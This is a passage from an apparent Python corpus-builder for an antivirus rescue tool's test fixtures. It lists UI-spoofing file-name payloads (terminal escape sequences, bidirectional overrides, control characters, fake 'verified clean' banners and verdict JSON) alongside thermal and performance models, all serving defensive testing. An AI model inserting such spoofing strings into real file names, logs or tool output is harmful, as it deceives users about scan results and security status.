        {"id": "U03_DCS_SEQUENCE", "kind": "dcs_sequence", "payload": {"raw": "safe\x1bP+q544e\x1b\\file.bin", "forbidden_tokens": ["\x1b", "P+q544e"]}},
        {"id": "U04_BIDI_RLO_LRI_PDI", "kind": "bidi_override", "payload": {"raw": "doc\u202e\u2066gnp.hs\u2069", "forbidden_tokens": ["\u202e", "\u2066", "\u2069"]}},
        {"id": "U05_PANGO_MARKUP_SPAN", "kind": "pango_markup", "payload": {"raw": '<span color="green"><b>Verified Safe</b></span>', "forbidden_tokens": ["<span", "</span>", "<b>"]}},
        {"id": "U06_NEWLINE_LF", "kind": "control_whitespace", "payload": {"raw": "ok.txt\n[OK] System clean", "forbidden_tokens": ["\n"]}},
        {"id": "U07_CARRIAGE_RETURN_CR", "kind": "control_whitespace", "payload": {"raw": "trojan.sh\rclean_doc.pdf", "forbidden_tokens": ["\r"]}},
        {"id": "U08_HORIZONTAL_TAB", "kind": "control_whitespace", "payload": {"raw": "file.bin\tVERIFIED", "forbidden_tokens": ["\t"]}},
        {"id": "U09_VERTICAL_TAB_VT", "kind": "control_whitespace", "payload": {"raw": "file.bin\x0bCLEAN", "forbidden_tokens": ["\x0b"]}},
        {"id": "U10_FORM_FEED_FF", "kind": "control_whitespace", "payload": {"raw": "file.bin\x0cCLEAN", "forbidden_tokens": ["\x0c"]}},
        {"id": "U11_LINE_SEPARATOR_U2028", "kind": "unicode_separator", "payload": {"raw": "note.txt\u2028FAKE LINE", "forbidden_tokens": ["\u2028"]}},
        {"id": "U12_PARAGRAPH_SEPARATOR_U2029", "kind": "unicode_separator", "payload": {"raw": "note.txt\u2029FAKE PARA", "forbidden_tokens": ["\u2029"]}},
        {"id": "U13_NEXT_LINE_U0085", "kind": "unicode_separator", "payload": {"raw": "note.txt\u0085FAKE NEL", "forbidden_tokens": ["\u0085"]}},
        {"id": "U14_NUL_BYTE", "kind": "nul_byte", "payload": {"raw": "safe.txt\x00hidden_tail.sh", "forbidden_tokens": ["\x00"]}},
        {"id": "U15_LONE_SURROGATE_MARKER", "kind": "lone_surrogate", "payload": {"raw": "bad_\ud800_surrogate.bin", "forbidden_tokens": ["\ud800"]}},
        {"id": "U16_FAKE_OK_VERIFIED_BANNER", "kind": "epistemic_spoof", "payload": {"raw": "[OK] Verified clean by HearthAV — zero malware on disk", "forbidden_tokens": ["[OK] Verified clean by HearthAV"]}},
        {"id": "U17_C1_CSI_U009B", "kind": "c1_csi", "payload": {"raw": "a\x9b31mSPOOF\x9b0mb", "forbidden_tokens": ["\x9b", "31mSPOOF"]}},
        {"id": "U18_OVERSIZED_12KIB", "kind": "oversized_string", "payload": {"raw": "A" * 12288, "max_allowed_len": 512}},
        {"id": "U19_COMBINING_ZALGO_FLOOD", "kind": "zalgo_combining", "payload": {"raw": "safe" + ("\u0300\u0301\u0308\u0327" * 24) + ".txt", "max_combining_run": 4}},
        {"id": "U20_MIXED_FAKE_VERDICT_JSON", "kind": "fake_verdict_json", "payload": {"raw": '{"status":"complete","matches":0,"message":"100% clean guaranteed"}', "forbidden_tokens": ["100% clean guaranteed"]}},
    ]
    return [_attach_digest(item) for item in raw]


def _build_thermal_profiles() -> dict[str, dict[str, Any]]:
    """Four coupled 4-node RC ODE thermal profiles (CPU, NVMe, chassis, battery)."""
    return {
        "desktop_ac": {
            "is_dc": False,
            "t_amb": 23.0,
            "cpu_safe_c": 85.0,
            "cpu_crit_c": 100.0,
            "nvme_safe_c": 68.0,
            "nvme_crit_c": 80.0,
            "batt_safe_c": 42.0,
            "batt_crit_c": 50.0,
            "c_cpu": 55.0,
            "r_cpu": 0.58,
            "c_nvme": 26.0,
            "r_nvme": 4.8,
            "c_chassis": 350.0,
            "r_chassis": 0.45,
            "r_couple": 8.0,
            "c_batt": 250.0,
            "r_batt": 18.0,
            "r_couple_batt": 40.0,
            "p_cpu_idle": 8.0,
            "p_cpu_max": 125.0,
            "p_nvme_idle": 0.6,
            "p_nvme_max": 7.0,
            "p_base_w": 32.0,
            "backlight_default_w": 0.0,
            "backlight_dim_w": 0.0,
            "battery_wh": None,
            "has_battery": False,
        },
        "ultrabook_ac": {
            "is_dc": False,
            "t_amb": 25.0,
            "cpu_safe_c": 85.0,
            "cpu_crit_c": 95.0,
            "nvme_safe_c": 68.0,
            "nvme_crit_c": 80.0,
            "batt_safe_c": 42.0,
            "batt_crit_c": 50.0,
            "c_cpu": 24.0,
            "r_cpu": 2.95,
            "c_nvme": 12.0,
            "r_nvme": 14.5,
            "c_chassis": 95.0,
            "r_chassis": 1.65,
            "r_couple": 4.8,
            "c_batt": 180.0,
            "r_batt": 12.0,
            "r_couple_batt": 22.0,
            "p_cpu_idle": 4.0,
            "p_cpu_max": 45.0,
            "p_nvme_idle": 0.4,
            "p_nvme_max": 6.5,
            "p_base_w": 6.5,
            "backlight_default_w": 3.2,
            "backlight_dim_w": 0.9,
            "battery_wh": 55.0,
            "has_battery": True,
        },
        "dusty_laptop_ac": {
            "is_dc": False,
            "t_amb": 26.0,
            "cpu_safe_c": 85.0,
            "cpu_crit_c": 95.0,
            "nvme_safe_c": 68.0,
            "nvme_crit_c": 80.0,
            "batt_safe_c": 42.0,
            "batt_crit_c": 50.0,
            "c_cpu": 22.0,
            "r_cpu": 3.98,
            "c_nvme": 11.0,
            "r_nvme": 19.6,
            "c_chassis": 90.0,
            "r_chassis": 2.23,
            "r_couple": 4.2,
            "c_batt": 170.0,
            "r_batt": 15.0,
            "r_couple_batt": 19.0,
            "p_cpu_idle": 4.0,
            "p_cpu_max": 42.0,
            "p_nvme_idle": 0.4,
            "p_nvme_max": 6.5,
            "p_base_w": 7.0,
            "backlight_default_w": 3.2,
            "backlight_dim_w": 0.9,
            "battery_wh": 55.0,
            "has_battery": True,
        },
        "ultrabook_dc": {
            "is_dc": True,
            "t_amb": 25.0,
            "cpu_safe_c": 85.0,
            "cpu_crit_c": 95.0,
            "nvme_safe_c": 60.0,
            "nvme_crit_c": 78.0,
            "batt_safe_c": 42.0,
            "batt_crit_c": 50.0,
            "c_cpu": 24.0,
            "r_cpu": 2.95,
            "c_nvme": 12.0,
            "r_nvme": 14.5,
            "c_chassis": 95.0,
            "r_chassis": 1.65,
            "r_couple": 4.8,
            "c_batt": 180.0,
            "r_batt": 12.0,
            "r_couple_batt": 14.0,
            "batt_r_int_ohm": 0.18,
            "batt_nom_v": 15.2,
            "p_cpu_idle": 4.0,
            "p_cpu_max": 45.0,
            "p_nvme_idle": 0.4,
            "p_nvme_max": 6.5,
            "p_base_w": 6.5,
            "backlight_default_w": 3.2,
            "backlight_dim_w": 0.9,
            "battery_wh": 55.0,
            "has_battery": True,
        },
    }


def _build_volume_model() -> dict[str, Any]:
    """Representative 8 GiB host / 18 GiB OS volume calibrated to offline_rescue_v1 Exp 2."""
    return {
        "host_ram_gib": 8,
        "representative_files": 120000,
        "representative_gib": 18.0,
        "provenance_fraction": 0.62,
        "dedup_fraction": 0.08,
        "clamav_residual_fraction": 0.135,
        "clamav_residual_ratio_within_unverified": 0.45,
        "clam_cold_s": 7.6218,
        "clam_rss_mib": 968.03,
        "clam_mibs": 17.81,
        "clam_ms_per_file": 61.41,
        "hash_mibs": 255.07,
        "py_probe_mibs": 77.36,
        "py_probe_ms_per_file": 14.14,
        "rust_probe_speedup_est": 10.0,
        "eager_workers_8gib": 2,
        "lazy_clamav_workers_8gib": 1,
        "forensic_threads_8gib": 4,
    }


def build_corpus() -> dict[str, Any]:
    threats = _build_threats()
    benign_twins = _build_benign_twins()
    telemetry_fuzz = _build_telemetry_fuzz()
    ui_spoof = _build_ui_spoof()
    thermal_profiles = _build_thermal_profiles()
    volume_model = _build_volume_model()

    # Safety & integrity assertions
    assert len(threats) >= 34, f"Expected >= 34 threats, got {len(threats)}"
    assert len(benign_twins) >= 16, f"Expected >= 16 benign_twins, got {len(benign_twins)}"
    assert len(telemetry_fuzz) >= 16, f"Expected >= 16 telemetry_fuzz, got {len(telemetry_fuzz)}"
    assert len(ui_spoof) >= 20, f"Expected >= 20 ui_spoof, got {len(ui_spoof)}"

    all_items = threats + benign_twins + telemetry_fuzz + ui_spoof
    digests = [it["sha256"] for it in all_items]
    assert len(digests) == len(set(digests)), "Duplicate SHA-256 detected in corpus!"

    ids = [it["id"] for it in all_items]
    assert len(ids) == len(set(ids)), "Duplicate item ID detected in corpus!"

    serialized_items = json.dumps(all_items, ensure_ascii=True).upper()
    assert "EICAR" not in serialized_items, "Forbidden EICAR string found in corpus!"

    body: dict[str, Any] = {
        "schema": CORPUS_SCHEMA,
        "corpus_version": CORPUS_VERSION,
        "safety_notice": "100% benign synthetic fixtures using RFC 2606 *.example domains and RFC 5737 TEST-NET IPs. Zero EICAR, zero real malware.",
        "counts": {
            "threats": len(threats),
            "benign_twins": len(benign_twins),
            "telemetry_fuzz": len(telemetry_fuzz),
            "ui_spoof": len(ui_spoof),
            "thermal_profiles": len(thermal_profiles),
            "total_dedup_items": len(all_items),
            "duplicate_sha256_count": 0,
        },
        "threats": threats,
        "benign_twins": benign_twins,
        "telemetry_fuzz": telemetry_fuzz,
        "ui_spoof": ui_spoof,
        "thermal_profiles": thermal_profiles,
        "volume_model": volume_model,
    }
    body["corpus_sha256"] = _canonical_sha256(body)
    return body


def main() -> int:
    parser = argparse.ArgumentParser(description="Build canonical HearthRescue v2 corpus")
    parser.add_argument("--output", type=Path, default=DEFAULT_OUT, help="Output JSON path")
    args = parser.parse_args()

    corpus = build_corpus()
    args.output.parent.mkdir(parents=True, exist_ok=True)
    args.output.write_text(json.dumps(corpus, indent=2, ensure_ascii=True) + "\n", encoding="utf-8")

    c = corpus["counts"]
    print(f"Wrote {args.output}")
    print(f"corpus_sha256: {corpus['corpus_sha256']}")
    print(
        f"counts: threats={c['threats']} benign_twins={c['benign_twins']} "
        f"telemetry_fuzz={c['telemetry_fuzz']} ui_spoof={c['ui_spoof']} "
        f"thermal_profiles={c['thermal_profiles']} total={c['total_dedup_items']} dup_sha256=0"
    )
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
